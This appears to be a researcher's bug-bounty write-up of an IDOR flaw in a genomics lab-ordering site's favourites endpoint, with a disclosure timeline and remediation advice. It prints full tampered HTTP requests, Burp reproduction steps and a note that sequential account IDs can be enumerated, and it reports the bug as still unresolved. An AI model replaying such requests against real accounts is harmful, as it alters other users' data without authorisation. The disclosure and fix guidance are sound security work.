---
layout: post
title: "Genomics Giant's Favourite-List IDOR"
date: 2026-11-30 08:00 +0530
categories: [Real-Life-Findings]
tags: [Real-Life-Findings]
image: /assets/dna-lab-hero.jpg
---

# Genomics Giant's Favourite-List IDOR

What's up everyone. This one is my favourite kind of bug: small, quiet, and completely broken. No fancy exploit chain, no zero-day — just a number in a request body that the server trusted blindly.

The target is a global genomics and lab-testing company. Scientists use its website to order DNA primers — short strands of DNA used to start a reaction in the lab — and they can save the ones they use often to a "favourite" list, the same way you save a favourite song in a music app. Click the little plus button next to a primer, and it lands in your favourites.

That plus button calls an endpoint called `MakeFavouritePrimers`. And that endpoint had a problem.

### The Exact Request

Here is the real request my browser sent when I clicked the plus button — every header, exactly as captured, with only the company's hostname hidden:

```http
POST /Services/EcomServices.asmx/MakeFavouritePrimers HTTP/1.1
Host: <host>
Sec-Ch-Ua: "Not;A=Brand";v="8", "Chromium";v="150", "Google Chrome";v="150"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/json; charset=UTF-8
Origin: https://<host>
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://<host>/en/ecom/my-account/my-sanger-samples-primers
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1, i
Connection: keep-alive

{"methodParameters":{"UserAccountId":"143342","ShowProgressBarAfter":0,"CloseProgressBarAfter":0}}
```

Look at that body. `UserAccountId: 143342`. That number is the account the primers get added to. And here is the whole bug: the server takes that number from the request body and uses it as the target account, without ever checking whether the logged-in session actually owns that account.

Now look at what is missing from those headers. No Cookie. No Authorization header. Nothing that says "this is who I am, prove it". The endpoint doesn't ask who you are at all — it only reads the number in the body.

### The Exploit: Change One Number

Think of it like a post office. You walk in with a parcel and write an address on it. A good post office checks your ID and makes sure you are allowed to send from that address. This post office just reads whatever address you wrote and delivers it there. So if you write someone else's address, your parcel goes to their house.

Same thing here. My account was `143342`. I changed the number by one:

```http
POST /Services/EcomServices.asmx/MakeFavouritePrimers HTTP/1.1
Host: <host>
Sec-Ch-Ua: "Not;A=Brand";v="8", "Chromium";v="150", "Google Chrome";v="150"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/json; charset=UTF-8
Origin: https://<host>
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://<host>/en/ecom/my-account/my-sanger-samples-primers
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1, i
Connection: keep-alive

{"methodParameters":{"UserAccountId":"143341","ShowProgressBarAfter":0,"CloseProgressBarAfter":0}}
```

The only difference in the entire request is `143342` became `143341`. I resent it, and the primers were added to the other account's favourite list. No victim password, no victim login, no victim session — just my own browser and a number changed by one.

The reproduction was simple, and I did it with two test accounts that were both mine:

1. Log in to one test account and open the My Sanger Samples & Primers section.
2. Select some primers and click the plus button to add them to favourites.
3. Intercept that request in Burp Suite and send it to the Repeater.
4. Change the `UserAccountId` value to the other account's predictable ID — just increment or decrement the number.
5. Resend the request. The primers are now in the second test account's favourite list, and the server never asked a single question.

### Why This Matters More Than "Favourites"

On its own, adding primers to someone's favourite list sounds harmless — it is not their bank account. But think about what it proves:

- **Add primers to another user's favourite list, remove them, or tamper with their account data** — any action the endpoint allows, for any account.
- **The account IDs are predictable.** `143341`, `143342`, `143343` — sequential numbers. An attacker doesn't need to know a victim; they can walk the whole sequence.
- **The same pattern was everywhere.** While testing further, I found the exact same IDOR in the `MakeFavouriteCellLines` endpoint — same flaw, same fix needed. The triage team asked me to file that one as a separate submission, which I did.
- **If one endpoint trusts a client-supplied ID without an ownership check, the others probably do too.** A favourite list is the canary. The same missing check on a more sensitive endpoint is a much bigger problem.

![Laboratory pipette dispensing liquid into test tubes](https://raw.githubusercontent.com/thepiyushkumarshukla/thepiyushkumarshukla.github.io/refs/heads/main/assets/pipette-test-tubes.jpg)

### The Timeline

- **21 Jul 2026** — I submitted the report with a full narrated video PoC of the complete exploit.
- **21 Jul 2026** — The same day, I told the team I had found the same IDOR in `MakeFavouriteCellLines`, another endpoint where the same "add to favourite list" action exists.
- **30 Jul 2026** — Bugcrowd validated the submission, confirmed it was reproducible, and marked it Triaged. The triage team asked me to create a new submission for the CellLines endpoint, since it is a different endpoint — which I did.
- **25 Aug 2026** — A month later, still no resolution. I messaged the team asking for the status to change to Resolved, pointing out that enough time had passed to patch a bug like this.
- **08 Sep 2026** — The customer replied: this is a known issue related to their previous VDP program, they are treating it as a new vulnerability, and I will be awarded reputation points. They apologized for the inconvenience.
- **Today** — the status is still Unresolved.

### The Fix

- **Never trust a user ID from the client.** The server must derive the user from the authenticated session or token — never from a value in the request body.
- **Enforce object-level authorization before processing the request.** The session must belong to the same `UserAccountId` being modified. If it doesn't, return 403 Forbidden.
- **Use non-predictable identifiers** where possible — but note that random IDs alone do not replace an authorization check. A random ID you can still read from your own traffic is still an ID you can replay.
- **Audit the sibling endpoints.** When one endpoint has this flaw, every endpoint that takes an account ID from the body needs the same check — `MakeFavouriteCellLines` was proof of that.

![Scientist looking into a microscope in a laboratory](https://raw.githubusercontent.com/thepiyushkumarshukla/thepiyushkumarshukla.github.io/refs/heads/main/assets/scientist-microscope.jpg)

## The Takeaway

- **The server should never ask the client "who is this for?"** — it should already know, from the session. The moment an endpoint reads an account ID out of the request body, it has handed the keys to the attacker.
- **Sequential IDs turn one bug into every account.** `143341`, `143342` — the attacker doesn't need a target list. The numbers are the target list.
- **"Favourites" is never just favourites.** The impact of an IDOR is decided by the missing check, not by the feature it lives in. The same missing check on an order, a sample, or a payment is a different headline.
- **When you find one, look for its siblings.** The same pattern in `MakeFavouriteCellLines` was found in the same session, because patterns repeat across a codebase.

> "Security is a process, not a product."
> — Bruce Schneier

The login worked. The session worked. The favourite button worked. The only thing missing from the whole process was the one step that mattered: asking whether this account belonged to the person asking.
